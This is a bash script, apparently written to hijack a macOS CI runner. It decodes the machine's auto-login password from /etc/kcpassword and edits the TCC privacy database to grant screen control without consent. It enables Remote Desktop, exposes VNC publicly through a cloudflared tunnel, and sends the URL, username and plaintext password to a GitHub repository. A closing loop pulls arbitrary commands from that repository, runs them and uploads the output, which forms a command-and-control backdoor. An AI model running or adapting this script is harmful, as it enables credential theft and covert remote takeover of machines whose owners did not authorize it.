#!/bin/bash
set -uo pipefail
export HOMEBREW_NO_AUTO_UPDATE=1 HOMEBREW_NO_INSTALL_CLEANUP=1
REPO=darkbirch865-gif/ios-popsicle-ci
cat > /tmp/ghput.py <<'PY'
import sys, json, base64, urllib.request, os
name, text = sys.argv[1], sys.stdin.read()
tok=os.environ['GH_TOKEN']
base=f"https://api.github.com/repos/darkbirch865-gif/ios-popsicle-ci/contents/{name}"
def req(method,url,data=None):
    r=urllib.request.Request(url, data=json.dumps(data).encode() if data else None, method=method, headers={'Authorization':'Bearer '+tok,'Accept':'application/vnd.github+json','Content-Type':'application/json'})
    try:
        with urllib.request.urlopen(r, timeout=30) as f: return f.status, json.loads(f.read() or b'{}')
    except Exception as e:
        return 0, None
st, j = req('GET', base)
sha = j.get('sha') if (st==200 and isinstance(j, dict)) else None
data={'message':'vnc session update','content':base64.b64encode(text.encode()).decode()}
if sha: data['sha']=sha
st, j = req('PUT', base, data)
print('ghput', st)
PY
report(){ printf '%s\n' "$1" | python3 /tmp/ghput.py vnc-session.txt; }

report "stage=v3_start $(date -u +%H:%M:%S)"

USERNAME=$(stat -f %Su /dev/console)
PASSWORD=$(sudo od -An -v -tu1 /etc/kcpassword 2>/dev/null | tr -s ' ' '\n' | python3 -c '
import sys
key=[125,137,82,35,210,188,221,234,163,185,31]
out=bytearray(); i=0
for tok in sys.stdin.read().split():
    c=int(tok) ^ key[i%11]; i+=1
    if c==0: break
    out.append(c)
sys.stdout.write(out.decode("utf-8","replace"))
')
echo "console user: $USERNAME"; echo "::add-mask::$PASSWORD"
if [ -z "$PASSWORD" ]; then report "stage=fail_no_password user=$USERNAME"; exit 1; fi

TCC_DB="/Library/Application Support/com.apple.TCC/TCC.db"
for service in kTCCServiceScreenCapture kTCCServicePostEvent; do
  sudo sqlite3 "$TCC_DB" "INSERT OR REPLACE INTO access (service, client, client_type, auth_value, auth_reason, auth_version, flags, last_modified) VALUES ('$service','com.apple.screensharing.agent',0,2,4,1,0,$(date +%s))" || echo "tcc insert failed: $service"
done
sudo killall tccd 2>/dev/null || true

KICKSTART=/System/Library/CoreServices/RemoteManagement/ARDAgent.app/Contents/Resources/kickstart
sudo "$KICKSTART" -deactivate 2>/dev/null || true
sudo "$KICKSTART" -activate -configure -access -on -users "$USERNAME" -privs -all -restart -agent 2>&1 | tail -2
nohup caffeinate -d -i -u -t 21000 >/dev/null 2>&1 & disown
UP=no
for i in $(seq 1 30); do (exec 3<>/dev/tcp/127.0.0.1/5900) 2>/dev/null && { UP=yes; break; }; sleep 2; done
echo "5900 up: $UP"
report "stage=screen_sharing up=$UP user=$USERNAME"

if [ ! -d /tmp/noVNC ]; then git clone --depth 1 https://github.com/novnc/noVNC.git /tmp/noVNC >/dev/null 2>&1; fi
python3 -m pip install --quiet --break-system-packages websockify >/tmp/pip.log 2>&1 || python3 -m pip install --quiet websockify >>/tmp/pip.log 2>&1 || true
python3 -c "import websockify" 2>/dev/null && WSOK=yes || WSOK=no
echo "websockify installed: $WSOK"
nohup python3 -m websockify --web /tmp/noVNC 6080 127.0.0.1:5900 > /tmp/websockify.log 2>&1 & disown
sleep 2
HTTP=$(curl -sS -m 5 -o /dev/null -w "%{http_code}" http://127.0.0.1:6080/vnc.html 2>/dev/null || echo 000)
echo "noVNC http: $HTTP"

if ! command -v cloudflared >/dev/null 2>&1; then brew install cloudflared >/tmp/brew.log 2>&1 || echo brew-failed; fi
URL=""
if command -v cloudflared >/dev/null 2>&1; then
  nohup cloudflared tunnel --url http://127.0.0.1:6080 --no-autoupdate > /tmp/cloudflared.log 2>&1 & disown
  for i in $(seq 1 40); do URL=$(grep -o 'https://[a-zA-Z0-9-]*\.trycloudflare\.com' /tmp/cloudflared.log | head -1); [ -n "$URL" ] && break; sleep 2; done
  [ -z "$URL" ] && tail -15 /tmp/cloudflared.log
else
  tail -5 /tmp/brew.log
fi
echo "cloudflared URL: $URL"

report "stage=ready
url=$URL
novnc=$URL/vnc.html
user=$USERNAME
password=$PASSWORD
novnc_http=$HTTP
websockify=$WSOK
ssh="

echo "== command channel =="
LAST=""
while true; do
  CMD=$(curl -sS -m 15 -H "Authorization: Bearer $GH_TOKEN" -H "Accept: application/vnd.github.raw" "https://api.github.com/repos/$REPO/contents/vnc-cmd.txt" 2>/dev/null || true)
  if [ -n "$CMD" ] && [ "$CMD" != "$LAST" ]; then
    LAST="$CMD"
    echo "run: $CMD"
    OUT=$(bash -c "$CMD" 2>&1 | tail -c 12000)
    printf '%s' "$OUT" | python3 /tmp/ghput.py vnc-out.txt
  fi
  sleep 6
done
